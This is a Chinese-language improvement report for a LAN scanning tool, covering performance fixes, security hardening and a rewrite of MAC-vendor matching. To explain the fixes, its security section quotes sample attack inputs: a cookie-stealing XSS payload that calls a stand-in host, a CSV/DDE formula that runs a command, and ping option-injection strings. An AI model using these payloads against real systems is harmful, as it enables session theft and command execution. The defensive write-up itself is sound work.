# LAN Scanner Pro 改进说明

本次改进覆盖三个方向：**性能优化**、**安全漏洞修复**、**MAC 厂商匹配修复**，并顺带修复了验证过程中暴露的若干功能性缺陷。

- 测试：`87 passed`（原有 3 个测试类 + 新增 MAC/安全/流水线测试）
- 基准：`python tools/benchmark.py`
- 数据审计：`python tools/audit_oui.py --oui-csv oui.csv`

---

## 一、性能优化

### 1.1 发现的瓶颈与处理方式

| # | 位置（改动前） | 问题 | 优化方案 |
|---|----------------|------|----------|
| 1 | `NetworkScanner.get_mac_address()` | 每台存活主机执行一次 `arp -a <ip>`，/24 全存活时产生 254 次进程创建 | 扫描前**一次性**读取整张 ARP 表，建立 `IP → MAC` 映射并在整轮扫描中复用 |
| 2 | `PortScanner.scan()` 被每台主机调用 | 每台主机新建一个线程池（线程数 = min(端口数, 100)）；/24 全存活时峰值线程数随主机数线性增长到数千 | 新增 `scan_many()`：把所有 `(IP, 端口)` 任务放进**同一个**线程池，线程数固定上限 1024 |
| 3 | `NetworkScanner.get_hostname()` | `socket.gethostbyaddr()` 没有超时参数，DNS 无响应时单台主机可阻塞数十秒，且拖住整个线程池 | 改为批量解析 `resolve_hostnames()`：固定 32 个守护线程 + 整体超时预算（默认 3s），超时返回“未知” |
| 4 | `MacAnalyzer._lookup_oui()` | 每个未命中 MAC 都重新打开 OUI 文件逐行扫描；且 `Path` 未导入导致该分支永远抛 `NameError`（见第三节） | 外部 OUI 库懒加载一次并缓存；厂商查询结果做实例级缓存 |
| 5 | `OSDetector._detect_by_mac()` | 每次调用重建 400 条 Apple 前缀列表（约 30KB 临时对象）；`_detect_by_ttl()` 再执行一次 ping（重复探测） | 复用 `MacAnalyzer` 的 OUI 索引；`detect()` 支持传入已有 TTL，避免二次 ping |
| 6 | `get_networks()` | 一次运行中被调用 2 次（主流程 + 自动扫描），每次都执行 `ipconfig`/`ip addr` | 模块级缓存，支持 `refresh=True` 强制刷新 |
| 7 | `scan_network()` | 忽略 CIDR 前缀，永远扫描 `x.x.x.1-254`；`/16` 也被当成 /24 | 用 `ipaddress` 解析网段并展开主机；单网段上限 4096；自动发现的过大网段降级为 /24 |
| 8 | `Exporter._generate_html()` | 循环内 `row += ...`、`rows += row` 拼接字符串 | 改为列表 + `''.join()` |
| 9 | MAC 查询链路 | 一次查询中 `normalize_mac()` 被调用 4~6 次（`is_broadcast`/`is_multicast`/`is_locally_administered` 各自重新解析） | 规范化一次，后续直接用首字节位运算判断 |

### 1.2 实测数据

环境：Windows 10 / Python 3.13，`tools/benchmark.py`；旧版数据在同一脚本、旧源码目录下采集。

| 指标 | 改动前 | 改动后 | 说明 |
|------|--------|--------|------|
| /24 扫描的 ARP 子进程调用 | **254 次** | **1 次** | 每台主机一次 → 整表一次 |
| 反向 DNS 无响应（3 台，各模拟 6s） | **6.0 s**（无超时，最坏可无限阻塞） | **1.0 s** | 整体 1s 预算，超时即返回 |
| 端口扫描峰值线程（40 主机 × 24 端口） | 1002 | 962 | 旧实现每主机一个线程池 |
| /24 全存活时端口扫描线程上限 | 约 2400~4600（取决于端口数） | 1024 | 固定上限，不再随主机数与端口数线性膨胀 |
| 端口扫描耗时（同上压测） | 0.345 s | 0.356 s | 基本持平 |

> 端口扫描的取舍：新实现把并发上限固定为 1024，牺牲了大网段下的一部分极限并发，换取线程数可控、不会因 `can't start new thread` 中断扫描。需要更低延迟时可调大 `scan_many(max_workers=...)`，或按 1.4 节改用 `asyncio`。
| MAC 查询吞吐（4000 个未登记 MAC） | 0.004 s（**实际未查库**，见 3.1） | 0.032 s（约 12.5 万次/秒） | 旧数据不可比 |
| HTML 导出 3000 行 | 0.013 s | 0.024~0.032 s | 增加 HTML 转义的安全成本 |
| `ipconfig` 调用次数 | 2 次/运行 | 1 次 | 结果缓存 |

> 说明：ARP 的子进程调用在基准中被 mock，耗时数字不能代表真实进程创建成本；关键指标是调用次数（254 → 1）。在 Windows 上单次进程创建约 5~15ms，254 次调用还会与 ping 进程争抢 CPU。

### 1.3 内存与稳定性收益

- 线程数从"每台主机一个线程池"改为全局固定上限，避免大网段扫描时的线程风暴与栈内存占用。
- 主机名解析线程从“每台主机一个”降为固定 32 个，且全部为守护线程，超时后不会阻止进程退出。
- 网段/端口/线程数均加上限与类型校验，配置错误不会演变成资源耗尽。

### 1.4 后续可做的优化

- 端口扫描改用 `asyncio`（Windows Proactor）可在 1~2 个线程内完成数千个并发连接，进一步降低线程开销。
- Ping 扫描可改为 ICMP 原始套接字或 `asyncio` 子进程池，减少进程创建。
- 内置 OUI 表可按需扩展为 IEEE 全量 MA-L 数据（约 4 万条），或定期从 `config/mac_vendor.db` 更新。

---

## 二、安全漏洞与修复

| # | 类型 | 位置 | 风险等级 | 修复 |
|---|------|------|----------|------|
| 1 | 存储型 XSS（CWE-79） | `Exporter._generate_html()` | 高 | 所有单元格、表头使用 `html.escape()`；页面加 CSP；Markdown 导出同时转义 `<`/`>` |
| 2 | CSV 公式注入（CWE-1236） | `Exporter.to_csv()` | 中高 | 以 `= + - @ \t \r` 开头的值前加单引号 |
| 3 | 路径穿越 / 路径校验绕过（CWE-22） | `Exporter._resolve_path()`、`src/main.py` 输出路径校验 | 中 | 裸文件名强制落在输出目录；拒绝含 `..` 的路径；`startswith` 改为 `Path.relative_to()` |
| 4 | 子进程参数注入（CWE-88） | `ping`/`arp`/`tracert` 调用 | 中 | 所有进入子进程的地址先经 `validate_ipv4()` 严格校验，拒绝 `-n`、`1.1.1.1 -t 1` 等输入 |
| 5 | 无超时阻塞 / 拒绝服务（CWE-400） | `arp` 调用、`gethostbyaddr()`、`ARPScanner.scan()` | 中 | 统一加 `timeout`；DNS 改为带预算的批量解析；移除“一次性 Popen 254 个进程且无等待上限”的实现 |
| 6 | 隐式提权（CWE-269） | `ARPScanner.refresh_cache()` | 中 | 删除 `sudo ip neigh flush all`，改为当前权限尝试刷新，失败仅记录 debug |
| 7 | 终端转义序列注入（CWE-117） | `NetworkScanner.print_results()` | 低 | 输出前清除 `\x00-\x1f\x7f` 控制字符 |
| 8 | 异常吞噬（CWE-703） | `get_hostname()` 等处裸 `except:` | 低 | 改为捕获 `OSError`/`socket.error`，避免吞掉 `KeyboardInterrupt` |
| 9 | 资源耗尽 | 网段、端口、线程数无上限 | 中 | 单网段 ≤4096 主机；端口限 1~65535；线程数上限 1024 |

### 2.1 重点说明

**XSS（高危）**：设备主机名来自反向 DNS（PTR 记录可由攻击者控制），厂商名来自 OUI 库。旧实现直接 `f"<td>{value}</td>"` 拼接，若内网存在主机名形如 `<script>fetch('http://x/'+document.cookie)</script>`，打开导出的 HTML 报告即执行脚本。现全部转义并加 CSP，报告中的任何文本都只能作为文本显示。

**CSV 公式注入**：主机名 `=cmd|' /C calc'!A0` 在 Excel/WPS 中会被当作公式，可能触发 DDE 命令执行。现在统一加 `'` 前缀，Excel 会按文本处理。

**路径穿越**：旧 `main.py` 用 `str(path).startswith(str(project_root))` 判断，`F:\局域网扫描\source_evil\x.csv` 能通过校验；`Exporter` 也允许 `../` 写到输出目录之外。现改为 `Path.relative_to()` 语义校验，并限制裸文件名只能落在输出目录。

**参数注入**：虽然调用使用列表参数、没有 `shell=True`，不存在 shell 注入，但 `ping -n 1 -w 1000 <ip>` 中若 `<ip>` 是 `-f` 之类的字符串，会被 ping 当作选项解析（例如 `-f` 为洪水模式）。`validate_ipv4()` 使用 `ipaddress` 严格解析，直接阻断。

**隐式提权**：扫描工具不应自动执行 `sudo`。旧代码在 `refresh_cache()` 中无条件调用 `sudo ip neigh flush all`，在配置了免密 sudo 的机器上会静默清空系统 ARP 表；在 Windows 上则必然失败。现改为按当前权限尝试，失败只记 debug。

### 2.2 顺带修复的功能性缺陷

| 缺陷 | 影响 | 修复 |
|------|------|------|
| Windows 中文系统 `arp`/`ipconfig` 输出为 GBK，`text=True` 按 UTF-8 解码 | 抛 `UnicodeDecodeError`，`stdout` 变 `None`，扫描直接崩溃（已在本机复现） | 新增 `run_capture()`：按 UTF-8 → 系统编码 → GBK 依次解码 |
| `python -m src.main` 无法导入 `scanner`（相对导入超出顶层包） | README 中的命令不可用；测试同样无法导入 | 统一为 `src.*` 导入，`tests/conftest.py` 加入项目根路径 |
| `Exporter` 把 `output/x.csv` 再拼一次输出目录 | 实际写到 `output/output/x.csv` | 显式路径按原路径解析 |
| CSV 仅取第一行字段 | 后续行出现新字段时 `DictWriter` 抛异常 | 收集所有行的字段并集 |
| `127.0.0.1` 被判为“网关/路由器” | 本机识别错误 | 回环地址优先判断 |
| `ARPScanner.scan()` 用 `startswith` 过滤网段 | `192.168.1` 会误匹配 `192.168.10.x` | 改为 `ipaddress` 子网判断 |
| `OSDetector._detect_by_ttl()` 固定使用 Linux `ping -c` | Windows 上 TTL 检测永远失败 | 按 `os.name` 分支 |
| 配置默认值浅拷贝 | 调用方修改配置会污染后续加载的默认值 | `copy.deepcopy` + 关键项范围校验 |
| 日志重复输出 | 同一行日志出现两次 | `logger.propagate = False` |

---

## 三、MAC 厂商匹配修复

### 3.1 根因分析

旧实现的核心只有三行：

```python
mac = mac.lower().strip()
mac_prefix = mac[:8]
vendor = self.VENDOR_DB.get(mac_prefix)
```

它隐含了“MAC 一定是 `aa:bb:cc:dd:ee:ff` 小写冒号格式”的假设，并叠加了多个独立问题：

1. **分隔符/大小写假设**
   - Windows `arp -a` 输出 `aa-bb-cc-dd-ee-ff`；
   - Cisco 设备/部分系统使用 `aabb.ccdd.eeff`；
   - 配置文件、数据库、API 调用可能传 `AABBCCDDEEFF`。
   - `mac[:8]` 会得到 `aa-bb-cc`、`aabbccdd` 等，永远匹配不到 `aa:bb:cc`。

2. **固定 8 字符切片 = 前缀长度错误**
   - 只有冒号格式下 `[:8]` 才等于 3 字节 OUI；其它格式下长度完全不对。

3. **`Path` 未导入（数据库更新失效）**
   - `_lookup_oui()` 中 `Path(...)` 触发 `NameError`，被 `except Exception` 吞掉并只记 debug；
   - 结果是 `config/mac_vendor.db` 这条官方更新通道**从未生效**，且失败无感。

4. **字典字面量重复键静默覆盖**
   - 同一 OUI 在“华为/Apple”“Apple/任天堂”等分类中重复出现；
   - Python dict 只保留**最后一个**声明，导致 10 个前缀被静默改判。

5. **随机 MAC 被当成厂商**
   - iOS/Android 的私有 Wi-Fi 地址会置位“本地管理位”（第一个字节 bit1）；
   - 旧逻辑不做判断，落入“未知”甚至偶然命中某个厂商前缀。

6. **内置数据本身存在错录**
   - 用 IEEE MA-L 注册表核对，991 条中有 176 条归属与注册信息明确矛盾（例如把 Cisco/Samsung/Intel 的前缀记成 Apple）。

7. **OUI 文件解析过于脆弱**
   - 只支持 `AA:BB:CC\t厂商`，不支持 IEEE `oui.csv`；
   - 每次查询都重新打开文件、逐行线性扫描，无缓存。

8. **两套前缀表漂移**
   - `is_virtual()` 内置一份虚拟化前缀列表，`VENDOR_DB` 又有一份；
   - `OSDetector` 另存 400 条 Apple 前缀，三处数据可能不一致。

### 3.2 新的匹配流程

```
normalize_mac()              # 统一大小写/分隔符，校验 12 位十六进制
  ↓
广播/多播判断                # 不参与厂商匹配
  ↓
虚拟化固定前缀               # VMware / VirtualBox / QEMU / Xen / Hyper-V / Parallels
  ↓
外部 OUI 库（可选）          # config/mac_vendor.db，支持 IEEE oui.csv 与文本格式，优先
  ↓
内置 OUI 索引                # 首个声明优先 + IEEE 修正表 + 显式裁决表
  ↓
本地管理位判断               # 未命中 → “本地管理(随机MAC)”
  ↓
未知
```

主要代码：

- `src/utils/mac.py`：`normalize_mac` / `extract_oui` / `oui_key` / 位标志判断（唯一实现）
- `src/analyzer/vendor_db.py`：内置 OUI 数据，改为**有序元组**以保留重复声明
- `src/analyzer/oui_corrections.py`：IEEE 核验后的修正表（自动生成）
- `src/analyzer/mac_analyzer.py`：索引构建、冲突检测、外部库加载、缓存

### 3.3 重复 OUI 的裁决结果

```python
OUI_OVERRIDES = {
    "00:10:18": "Broadcom",   # 原 惠普/三星
    "a4:08:ea": "Murata",     # 原 小米/网件
    "b0:7f:b9": "网件",        # 原 Apple/网件
    "b8:8a:60": "Intel",      # 原 微软Xbox/任天堂
}
```

其余重复项按“首个声明”处理，并全部记录在 `MacAnalyzer.OUI_CONFLICTS` 中供审计。

| OUI | 旧结果（最后声明） | 新结果（IEEE 核验） |
|-----|--------------------|----------------------|
| `e0:24:7f` | Apple | 华为 |
| `a4:08:ea` | 网件 | Murata |
| `a4:5e:60` | 任天堂 | Apple |
| `a8:86:dd` | 微软Xbox | Apple |
| `b0:7f:b9` | 网件 | 网件 |
| `f0:99:b6` | 任天堂 | Apple |
| `f8:db:88` | 任天堂 | 戴尔 |
| `00:10:18` | 三星 | Broadcom |
| `b8:8a:60` | 任天堂 | Intel |
| `fc:5e:7c` | 任天堂 | 微软Xbox（未注册，保留首个声明） |

### 3.4 数据修复结果

- 内置条目：991 条 → 唯一 OUI 981 个（10 个重复前缀）
- 自动生成 176 条 IEEE 修正，例如：
  - `88:53:d4` Apple → 华为
  - `7c:49:eb` Apple → 小米
  - `84:6f:ce` Apple → OPPO
  - `64:d4:da` Apple → Intel
  - `f8:72:ea` Apple → Cisco
- 审计结果：`疑似错录 0 条`、`代工厂归属 23 条（保留）`、`MA-L 中不存在 32 条`（含 QEMU `52:54:00` 及部分 MA-M/MA-S 前缀）

### 3.5 典型匹配效果对比

| 输入 | 旧结果 | 新结果 | 原因 |
|------|--------|--------|------|
| `AA-BB-CC-DD-EE-FF` | 未知 | 本地管理(随机MAC) | 分隔符 + 本地管理位 |
| `aabbccddeeff` | 未知 | 本地管理(随机MAC) | 前缀切片错误 |
| `aabb.ccdd.eeff` | 未知 | 本地管理(随机MAC) | Cisco 点分格式 |
| `a4-5e-60-11-22-33` | 未知 | Apple | Windows 短横线格式 |
| `88:53:d4:00:00:01` | Apple | 华为 | 数据错录 |
| `7c:49:eb:00:00:01` | Apple | 小米 | 数据错录 |
| `e0:24:7f:00:00:01` | Apple | 华为 | 重复键覆盖 |
| `da:a1:19:00:00:01` | 未知 | 本地管理(随机MAC) | 随机 MAC 识别 |
| `00:50:56:aa:bb:cc` | VMware | VMware | 虚拟化前缀 |

### 3.6 数据库更新机制

运行时优先级：`config/mac_vendor.db` > 内置表（含修正表）。

```bash
# 1) 下载 IEEE MA-L 导出文件
#    https://standards-oui.ieee.org/oui/oui.csv
# 2) 放到 config/mac_vendor.db（CSV 或 AABBCC<TAB>厂商 均可）
# 3) 审计内置数据
python tools/audit_oui.py --oui-csv config/mac_vendor.db

# 4) 需要更新内置表时，重新生成修正表
python tools/build_oui_corrections.py --oui-csv oui.csv
```

---

## 四、行为变化与兼容性

1. **导入方式统一**：所有入口、测试、工具均使用 `src.*`。`from scanner import ...` 在包外不再可用（改动前该方式本身就无法工作）。
2. **厂商名新增取值**：`本地管理(随机MAC)`、`广播地址`、`多播地址`，以及修正后的 `Broadcom`/`Intel`/`Murata`/`OPPO`/`Cisco` 等。
3. **设备类型**：新增 `随机MAC设备`；厂商未知时仍会按 IP/MAC 继续判断（旧实现直接返回“未知设备”，导致网关识别失效）。
4. **大网段自动降级**：自动发现到 `/16` 时提示并缩为 `/24`；CLI 显式指定 `/8` 会报错退出（退出码 2）；交互式 `run.py` 会自动降级为 /24。
5. **导出路径**：`--output` 必须是项目目录内的路径；裸文件名写入 `./output/`；导出返回绝对路径。
6. **CLI 新增**：`--no-hostname`、端口范围（`8000-8100`）、`-f markdown`；`-w/-t` 未指定时读取配置文件。
7. **配置文件新增**：`scanner.resolve_hostnames`、`scanner.hostname_timeout`。

---

## 五、改动文件清单

| 文件 | 说明 |
|------|------|
| `src/utils/mac.py` | 新增：MAC 规范化与 OUI 工具 |
| `src/analyzer/vendor_db.py` | 新增：内置 OUI 数据（有序、保留重复项） |
| `src/analyzer/oui_corrections.py` | 新增：176 条 IEEE 修正（自动生成） |
| `src/analyzer/mac_analyzer.py` | 重写：索引/冲突/缓存/外部库/随机 MAC |
| `src/analyzer/device_analyzer.py` | 重写：未知厂商回退、随机 MAC、frozenset |
| `src/analyzer/os_detector.py` | 重写：复用 OUI、TTL 平台分支、支持传入 TTL |
| `src/scanner/network_scanner.py` | 重写：五阶段流水线、批量 ARP/端口/DNS、输出净化 |
| `src/scanner/ping_scanner.py` | 重写：IP 校验、DEVNULL、结果按输入排序、平台分支 |
| `src/scanner/port_scanner.py` | 重写：`scan_many` 单池批量、端口校验 |
| `src/scanner/arp_scanner.py` | 重写：整表读取、子网过滤、去 sudo、受控探测 |
| `src/utils/network.py` | 重写：校验/网段/ARP/DNS/编码/超时 |
| `src/utils/export.py` | 重写：XSS/CSV 注入/路径穿越/字段并集 |
| `src/utils/config.py` | 深拷贝 + 配置范围校验 |
| `src/utils/logger.py` | 禁止向 root 传播、文件 handler 去重 |
| `src/utils/__init__.py` | 导出新工具函数 |
| `src/main.py` | `src.*` 导入、路径校验、配置生效、端口范围 |
| `config/config.yaml` | 新增主机名解析选项 |
| `build.py` | 补充新模块的 hidden-import |
| `AGENTS.md` / `README.md` | 同步架构、导入约定与 OUI 更新说明 |
| `tests/*` | 新增 3 个测试文件；修正导入与 mock；共 87 项 |
| `tools/audit_oui.py` | 新增：OUI 数据审计 |
| `tools/build_oui_corrections.py` | 新增：修正表生成 |
| `tools/benchmark.py` | 新增：性能基准 |

---

## 六、验证方式

```bash
# 单元测试
pytest tests -q
# 87 passed

# 编译检查
python -m compileall -q src tools tests

# 数据审计（需先下载 IEEE oui.csv）
python tools/audit_oui.py --oui-csv oui.csv
# [重复声明] 10 个前缀
# [注册表中不存在] 32 条
# [疑似错录] 0 条
# [代工厂归属] 23 条

# 端到端冒烟（本机回环）
python -m src.main -n 127.0.0.1 --no-ports --no-hostname -o output/smoke.csv
# ✅ 发现 1 个活跃设备；CSV 正常写入

# 性能基准
python tools/benchmark.py
```

---

## 七、后续建议

1. **端口扫描异步化**：`asyncio` + Proactor 可将数千并发连接压到个位数线程，进一步减少内存与上下文切换。
2. **定期更新 OUI**：IEEE 每月更新 MA-L；建议在发布流程中加入 `tools/build_oui_corrections.py` 与审计步骤。
3. **精简 `requirements.txt`**：当前列出的 `scapy`、`pandas`、`matplotlib`、`plotly`、`redis`、`alembic` 等均未在 CLI 路径使用，安装体积与供应链暴露面偏大。
4. **删除 `1.py`**：这是一个未完成的口令哈希爆破草稿（含硬编码 salt/hash、引用未定义的 `common_passwords`），既不能运行也不应留在仓库中。
5. **`src/database/` 仍未接入 CLI**：如短期没有历史记录需求，可在 README 中标注为“预留模块”，避免误用。
